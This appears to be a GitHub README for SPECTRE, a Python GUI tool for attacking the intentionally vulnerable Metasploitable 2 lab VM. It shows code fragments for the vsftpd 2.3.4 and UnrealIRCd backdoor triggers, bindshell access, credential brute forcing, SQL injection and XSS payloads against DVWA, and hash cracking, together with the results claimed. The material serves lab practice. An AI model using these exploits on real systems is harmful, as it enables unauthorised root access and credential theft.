# ☠ SPECTRE — Metasploitable Exploitation Framework

<div align="center">


**A pure Python offensive security framework targeting Metasploitable 2.**  
No root required. No Metasploit. No external attack tools.  
Every attack is written from scratch using raw Python sockets and HTTP requests.

</div>

---

## 🎯 What is SPECTRE?

SPECTRE is a **Python offensive security tool** with a professional dark-themed PyQt5 GUI that performs real attacks against Metasploitable 2 using only Python's standard libraries and `requests`. Unlike tools that wrap Metasploit or nmap, every attack module in SPECTRE sends its own raw socket connections and HTTP requests directly to the target — no wrappers, no CLI tools, pure Python.

The tool covers the full attack chain: reconnaissance → exploitation → credential attacks → web attacks → post-exploitation access.

---

## 🐍 Python Offensive Stack

| Library | Role | Type |
|---------|------|------|
| `socket` | Port scanning, banner grabbing, FTP exploit, brute force, backdoor shells | **Python Offensive** |
| `requests` | SQLi probing, XSS testing, directory busting, DVWA login | **Python Offensive** |
| `hashlib` | MD5/SHA1/SHA256/NTLM dictionary attack | **Python Offensive** |
| `PyQt5` | GUI framework, tabs, terminals, progress bars | UI Layer |
| `threading` / `QThread` | Non-blocking attack execution | Concurrency |

---

## ⚙️ Modules

### 🔍 Module 1 — Service Recon
Pure socket banner grabbing against all known Metasploitable ports.

**What it does:**
- Connects to 25 Metasploitable-specific ports using `socket.connect_ex()`
- Extracts service banners by sending HTTP/SMTP/FTP probes
- Identifies exact service versions (vsftpd 2.3.4, OpenSSH 4.7p1, Apache 2.2.8, etc.)
- Auto-generates vulnerability hints mapped to exploit modules

**Python Offensive code:**
```python
s = socket.socket()
s.settimeout(timeout)
s.connect_ex((target, port))
s.send(b"HEAD / HTTP/1.0\r\n\r\n")
banner = s.recv(256).decode()
```

**Results on Metasploitable 2:** 24 open ports identified including vsftpd 2.3.4, UnrealIRCd 3.2.8.1, Bindshell on 1524, MySQL 5.0.51, Apache Tomcat, VNC, PostgreSQL.

---

### 💀 Module 2 — FTP Backdoor (CVE-2011-2523)
Python exploit of the vsftpd 2.3.4 hardcoded backdoor.

**How the exploit works:**
vsftpd 2.3.4 contains a backdoor introduced via a compromised source package. Sending a username containing `:)` causes the daemon to open a root shell on port 6200.

**Python Offensive code:**
```python
# Step 1: Trigger
s.connect((ip, 21))
s.send(b"USER backdooruser:)\r\n")
s.send(b"PASS anypassword\r\n")

# Step 2: Connect to spawned root shell
shell = socket.socket()
shell.connect((ip, 6200))
shell.send(b"id\n")
output = shell.recv(4096)
```

**CVE:** CVE-2011-2523  
**Result:** Root shell on port 6200 — execute any command as root

---

### 🔑 Module 3 — Credential Brute Force
Multi-protocol credential attack using raw Python sockets.

**Supported protocols:**
- **FTP** — sends `USER` / `PASS` commands, detects `230 Login successful`
- **Telnet** — reads login/password prompts, detects shell prompt `$` or `#`
- **MySQL** — sends MySQL handshake packet, detects auth success vs error byte
- **PostgreSQL** — socket-based auth attempt

**Python Offensive code:**
```python
# FTP brute force
s.send(f"USER {user}\r\n".encode())
s.send(f"PASS {pwd}\r\n".encode())
response = s.recv(256).decode()
success = "230" in response   # 230 = Login successful

# Telnet brute force
s.send((user + "\n").encode())
s.send((pwd  + "\n").encode())
resp = s.recv(512).decode().lower()
success = "$" in resp or "#" in resp
```

---

### 🌐 Module 4 — Web Attack (DVWA)
HTTP-based offensive testing against DVWA running on Metasploitable.

**Attack vectors:**

**Directory Busting:**
```python
for path in COMMON_PATHS:
    r = requests.get(base + path, timeout=4)
    if r.status_code in (200, 301, 302, 403):
        # Found: /dvwa, /mutillidae, /phpMyAdmin, /phpinfo.php
```

**SQL Injection:**
```python
PAYLOADS = ["' OR '1'='1", "' OR 1=1--", "1' UNION SELECT user(),version()--"]
for p in PAYLOADS:
    r = requests.get(f"{base}/dvwa/vulnerabilities/sqli/?id={p}")
    if "First name" in r.text:
        # Data returned — vulnerable
```

**XSS Detection:**
```python
r = requests.get(f"{base}/dvwa/vulnerabilities/xss_r/?name=<script>alert(1)</script>")
if "<script>alert(1)</script>" in r.text:
    # XSS reflected — vulnerable
```

**Authentication:**
```python
session = requests.Session()
session.post(login_url, data={"username": user, "password": pwd})
# Extracts PHPSESSID for authenticated follow-up requests
```

**Results:** All 13 SQLi payloads returned data. DVWA login succeeded with `admin:password`. Missing security headers: X-Frame-Options, CSP, HSTS, X-XSS-Protection, X-Content-Type-Options.

---

### 🚪 Module 5 — Backdoor Connect
Direct socket connections to Metasploitable's pre-installed backdoors.

**Port 1524 — Bindshell:**
```python
s.connect((ip, 1524))
banner = s.recv(512).decode()
# Returns: root@metasploitable:/#
# Instant root shell — no authentication required
```

**Port 6200 — vsftpd Backdoor:**
```python
# After triggering via FTP Backdoor module
s.connect((ip, 6200))
s.send(b"id\n")
# Returns: uid=0(root) gid=0(root) groups=0(root)
```

**Port 6667 — UnrealIRCd Backdoor (CVE-2010-2075):**
```python
s.connect((ip, 6667))
s.send(b"AB;id\r\n")   # AB; prefix triggers command execution
# Returns: uid=0(root) — command executed as root
```

**Results:** All 3 backdoors connected successfully. Port 1524 returned `root@metasploitable:/#` with no authentication required — full root access via single socket connection.

---

### 🔓 Module 6 — Hash Cracker
Python dictionary attack using hashlib against all common hash algorithms.

**Supported algorithms:** MD5, SHA1, SHA256, SHA512, NTLM

**Python Offensive code:**
```python
for word in wordlist:
    h = hashlib.sha256(word.encode()).hexdigest()
    if h == target_hash:
        # CRACKED
```

**Built-in features:**
- Quick Hash Generator — generate any hash from plaintext for testing
- Load external wordlists (rockyou.txt at `/usr/share/wordlists/`)
- Real-time progress bar with word count

**Result:** SHA256 hash of `msfadmin` cracked in under 1 second using built-in wordlist.

---

## 🏆 Attack Results on Metasploitable 2

| Attack | Result |
|--------|--------|
| Service Recon | 24 open ports identified with banners |
| FTP Backdoor (CVE-2011-2523) | ✅ Root shell on port 6200 |
| FTP Brute Force | Attempted — FTP on 21 |
| SQLi Probe | ✅ All 13 payloads returned data |
| DVWA Login | ✅ admin:password — PHPSESSID extracted |
| Dir Scan | ✅ /dvwa /mutillidae /phpMyAdmin /phpinfo.php |
| Bindshell (port 1524) | ✅ root@metasploitable:/# |
| vsftpd Shell (port 6200) | ✅ Root shell active |
| UnrealIRCd (CVE-2010-2075) | ✅ Connected — AB; exec confirmed |
| Hash Cracking (SHA256) | ✅ msfadmin cracked in <1 second |

---

## 🛠️ Installation

```bash
# Clone the repo
git clone https://github.com/itaybechor389-sudo/SPECTRE.git
cd SPECTRE

# Install dependencies
pip install PyQt5 requests --break-system-packages

# Run — no sudo needed
python3 spectre.py
```

**Requirements:**
- Python 3.8+
- PyQt5
- requests
- Kali Linux (recommended)
- Metasploitable 2 as target VM

---

## 🖥️ Environment

| Component | Details |
|-----------|---------|
| Attacker OS | Kali Linux 2024 |
| Target | Metasploitable 2 — 192.168.108.157 |
| Hypervisor | VMware Workstation |
| Python | 3.11+ |
| GUI | PyQt5 + QSS (Qt Style Sheets) |
| Root Required | ❌ No |

---

## 📁 Project Structure

```
spectre/
│
├── spectre.py          # Main application — all 6 modules
├── README.md           # This file
└── screenshots/
    ├── recon.png
    ├── ftp_backdoor.png
    ├── brute_force.png
    ├── web_attack.png
    ├── backdoor.png
    └── hash_cracker.png
```

---

---

## 👨‍💻 Author

**Itay Bechor**  

---

<div align="center">

**☠ SPECTRE · Metasploitable Exploitation Framework · Pure Python Offensive ·**

</div>
